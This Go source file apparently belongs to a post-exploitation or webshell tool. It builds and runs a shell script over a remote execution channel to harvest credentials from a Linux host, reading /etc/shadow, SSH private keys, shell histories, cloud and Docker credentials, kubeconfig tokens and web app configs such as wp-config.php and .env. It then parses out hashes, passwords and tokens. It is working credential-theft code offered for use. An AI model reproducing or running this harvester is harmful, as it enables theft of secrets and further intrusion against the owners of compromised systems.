package collect

import (
	"context"
	"encoding/base64"
	"fmt"
	"regexp"
	"sort"
	"strings"
)

// linuxCollectScript 用一条 sh 脚本读取常见凭据/配置文件；
// 只依赖 sh + cat/find/base64（base64 可选，失败时退回原文）。
func linuxCollectScript() string {
	files := []string{
		"/etc/passwd", "/etc/shadow",
		`"$HOME/.ssh/id_rsa"`, `"$HOME/.ssh/id_ed25519"`, `"$HOME/.ssh/authorized_keys"`,
		`"$HOME/.bash_history"`, `"$HOME/.zsh_history"`,
		`"$HOME/.my.cnf"`, `"$HOME/.pgpass"`, `"$HOME/.git-credentials"`,
		`"$HOME/.aws/credentials"`, `"$HOME/.azure/azureProfile.json"`,
		`"$HOME/.config/gcloud/application_default_credentials.json"`,
		`"$HOME/.docker/config.json"`, `"$HOME/.kube/config"`,
	}
	var b strings.Builder
	b.WriteString(`for f in ` + strings.Join(files, " ") + `; do if [ -f "$f" ]; then `)
	b.WriteString(`echo "###ASP_FILE:$f"; head -c 262144 "$f" 2>/dev/null; echo; echo "###ASP_END"; fi; done; `)
	// 常见 Web 配置文件（不扫全盘：限深度/大小/数量）。
	b.WriteString(`for f in $(find /var/www /home /opt /usr/local -maxdepth 4 -type f \( `)
	b.WriteString(`-name 'wp-config.php' -o -name '.env' -o -name '*.env' -o -name 'config.php' -o -name 'database.php' `)
	b.WriteString(`-o -name 'settings.py' -o -name 'web.config' -o -name 'appsettings.json' -o -name '*.properties' `)
	b.WriteString(`\) -size -262144c 2>/dev/null | head -n 80); do `)
	b.WriteString(`echo "###ASP_FILE:$f"; head -c 131072 "$f" 2>/dev/null; echo; echo "###ASP_END"; done 2>/dev/null`)
	return b.String()
}

var reSection = regexp.MustCompile(`(?ms)###ASP_FILE:([^\n]+)\n(.*?)###ASP_END`)

// CollectLinux 收集 Linux 凭据（脚本输出 → Go 解析）。
func CollectLinux(ctx context.Context, run Runner) ([]Credential, []string) {
	if run == nil {
		return nil, []string{"执行通道不可用"}
	}
	out := clean(run(ctx, linuxCollectScript()))
	if strings.TrimSpace(out) == "" {
		return nil, []string{"未读取到任何文件（权限不足或命令被禁用）"}
	}
	var creds []Credential
	var warns []string
	seenFiles := 0
	for _, m := range reSection.FindAllStringSubmatch(out, -1) {
		path := strings.TrimSpace(m[1])
		content := m[2]
		seenFiles++
		creds = append(creds, parseLinuxFile(path, content)...)
	}
	creds = append(creds, parseHistory(out)...)
	if seenFiles == 0 {
		warns = append(warns, "没有匹配到可读文件（可能 disable_functions 限制了 shell 执行）")
	}
	return dedupe(creds), warns
}

func parseLinuxFile(path, content string) []Credential {
	base := path
	switch {
	case strings.HasSuffix(base, "/etc/shadow") && strings.Contains(base, "shadow"):
		return parseShadow(content)
	case strings.HasSuffix(base, "id_rsa") || strings.HasSuffix(base, "id_ed25519"):
		if !strings.Contains(content, "PRIVATE KEY") {
			return nil
		}
		return []Credential{{Source: "ssh-key", Protocol: "ssh", User: "-", Secret: strings.TrimSpace(content),
			SecretType: "key", Detail: path}}
	case strings.HasSuffix(base, "authorized_keys"):
		n := 0
		for _, l := range strings.Split(content, "\n") {
			if strings.TrimSpace(l) != "" && !strings.HasPrefix(strings.TrimSpace(l), "#") {
				n++
			}
		}
		if n == 0 {
			return nil
		}
		return []Credential{{Source: "ssh-authorized", Protocol: "ssh", User: "-",
			Secret: fmt.Sprintf("%d 个公钥", n), SecretType: "note", Detail: path}}
	case strings.HasSuffix(base, ".my.cnf"):
		return parseMyCnf(content)
	case strings.HasSuffix(base, ".pgpass"):
		return parsePgpass(content, path)
	case strings.HasSuffix(base, ".git-credentials"):
		return parseGitCredentials(content)
	case strings.HasSuffix(base, ".aws/credentials"):
		return parseAWSCredentials(content)
	case strings.HasSuffix(base, "application_default_credentials.json"), strings.HasSuffix(base, "azureProfile.json"):
		return parseCloudJSON(content, path)
	case strings.HasSuffix(base, ".docker/config.json"):
		return parseDockerConfig(content, path)
	case strings.HasSuffix(base, ".kube/config"):
		return parseKubeconfig(content, path)
	}
	// 常见 Web 配置：按通用 secret 规则提取。
	var out []Credential
	for _, m := range ExtractSecrets(content) {
		out = append(out, Credential{Source: "config", Protocol: "secret", User: path,
			Secret: m.Value, SecretType: "note", Detail: m.Rule})
	}
	return out
}

func parseShadow(content string) []Credential {
	var out []Credential
	for _, line := range strings.Split(content, "\n") {
		parts := strings.Split(line, ":")
		if len(parts) < 2 || parts[0] == "" || parts[1] == "" {
			continue
		}
		hash := parts[1]
		if hash == "*" || hash == "!" || strings.HasPrefix(hash, "!") || hash == "!!" {
			continue
		}
		proto := "shadow"
		if strings.HasPrefix(hash, "$6$") {
			proto = "sha512crypt"
		} else if strings.HasPrefix(hash, "$5$") {
			proto = "sha256crypt"
		} else if strings.HasPrefix(hash, "$y$") {
			proto = "yescrypt"
		}
		out = append(out, Credential{Source: "linux-shadow", Protocol: proto, User: parts[0],
			Secret: hash, SecretType: "hash", Detail: "/etc/shadow"})
	}
	return out
}

var reMyCnf = regexp.MustCompile(`(?im)^\s*(user|password)\s*=\s*(.+?)\s*$`)

func parseMyCnf(content string) []Credential {
	user, pass := "", ""
	for _, m := range reMyCnf.FindAllStringSubmatch(content, -1) {
		switch strings.ToLower(m[1]) {
		case "user":
			user = m[2]
		case "password":
			pass = m[2]
		}
	}
	if pass == "" {
		return nil
	}
	return []Credential{{Source: "mysql", Protocol: "mysql", User: user, Secret: pass, SecretType: "password", Detail: "~/.my.cnf"}}
}

func parsePgpass(content, path string) []Credential {
	var out []Credential
	for _, line := range strings.Split(content, "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		p := strings.Split(line, ":")
		if len(p) < 5 {
			continue
		}
		out = append(out, Credential{Source: "postgres", Protocol: "postgres",
			User: p[3], Secret: p[4], SecretType: "password", Host: p[0], Detail: path})
	}
	return out
}

var reGitCred = regexp.MustCompile(`(?m)https?://([^:/@\s]+):([^@\s]+)@([^\s]+)`)

func parseGitCredentials(content string) []Credential {
	var out []Credential
	for _, m := range reGitCred.FindAllStringSubmatch(content, -1) {
		out = append(out, Credential{Source: "git", Protocol: "http", User: m[1], Secret: m[2],
			SecretType: "password", Host: m[3], Detail: "~/.git-credentials"})
	}
	return out
}

func parseAWSCredentials(content string) []Credential {
	var out []Credential
	profile, key, secret := "default", "", ""
	flush := func() {
		if key != "" || secret != "" {
			out = append(out, Credential{Source: "aws", Protocol: "aws", User: profile,
				Secret: strings.TrimSpace(key + ":" + secret), SecretType: "token", Detail: "~/.aws/credentials"})
		}
		key, secret = "", ""
	}
	for _, line := range strings.Split(content, "\n") {
		t := strings.TrimSpace(line)
		if strings.HasPrefix(t, "[") && strings.HasSuffix(t, "]") {
			flush()
			profile = strings.Trim(t, "[]")
			continue
		}
		if i := strings.Index(t, "="); i > 0 {
			k := strings.TrimSpace(t[:i])
			v := strings.TrimSpace(t[i+1:])
			switch k {
			case "aws_access_key_id":
				key = v
			case "aws_secret_access_key":
				secret = v
			}
		}
	}
	flush()
	return out
}

var reJSONSecret = regexp.MustCompile(`(?i)"(client_secret|refresh_token|access_token|id_token|password|secret)"\s*:\s*"([^"]+)"`)

func parseCloudJSON(content, path string) []Credential {
	var out []Credential
	for _, m := range reJSONSecret.FindAllStringSubmatch(content, -1) {
		out = append(out, Credential{Source: "cloud", Protocol: "oauth", User: strings.ToLower(m[1]),
			Secret: m[2], SecretType: "token", Detail: path})
	}
	return out
}

var reDockerAuth = regexp.MustCompile(`"auth"\s*:\s*"([A-Za-z0-9+/=]+)"`)

func parseDockerConfig(content, path string) []Credential {
	var out []Credential
	for _, m := range reDockerAuth.FindAllStringSubmatch(content, -1) {
		raw, err := base64.StdEncoding.DecodeString(m[1])
		if err != nil {
			continue
		}
		parts := strings.SplitN(string(raw), ":", 2)
		if len(parts) != 2 {
			continue
		}
		out = append(out, Credential{Source: "docker", Protocol: "registry", User: parts[0],
			Secret: parts[1], SecretType: "password", Detail: path})
	}
	return out
}

var reKubeToken = regexp.MustCompile(`(?m)^\s*token:\s*([^\s#]+)`)

func parseKubeconfig(content, path string) []Credential {
	var out []Credential
	for _, m := range reKubeToken.FindAllStringSubmatch(content, -1) {
		out = append(out, Credential{Source: "k8s", Protocol: "kube", User: "-",
			Secret: m[1], SecretType: "token", Detail: path})
	}
	return out
}

var reHistorySecret = regexp.MustCompile(`(?i)(password|passwd|mysql\s+-[^ ]*-p\S+|sshpass\s+-p\s*\S+|export\s+\w*(token|secret|key)\w*=)`)
var reHistoryValue = regexp.MustCompile(`(?i)(-p\S+|sshpass\s+-p\s*(\S+))`)

func parseHistory(out string) []Credential {
	var res []Credential
	seen := map[string]bool{}
	for _, line := range strings.Split(out, "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "###") || len(line) > 300 {
			continue
		}
		if !reHistorySecret.MatchString(line) {
			continue
		}
		if seen[line] {
			continue
		}
		seen[line] = true
		res = append(res, Credential{Source: "history", Protocol: "note", User: "-",
			Secret: line, SecretType: "note", Detail: "shell history"})
		if len(res) >= 30 {
			break
		}
	}
	return res
}

func dedupe(in []Credential) []Credential {
	seen := map[string]bool{}
	out := make([]Credential, 0, len(in))
	for _, c := range in {
		c = c.WithID()
		if seen[c.ID] {
			continue
		}
		seen[c.ID] = true
		out = append(out, c)
	}
	sort.Slice(out, func(i, j int) bool { return out[i].Source < out[j].Source })
	return out
}
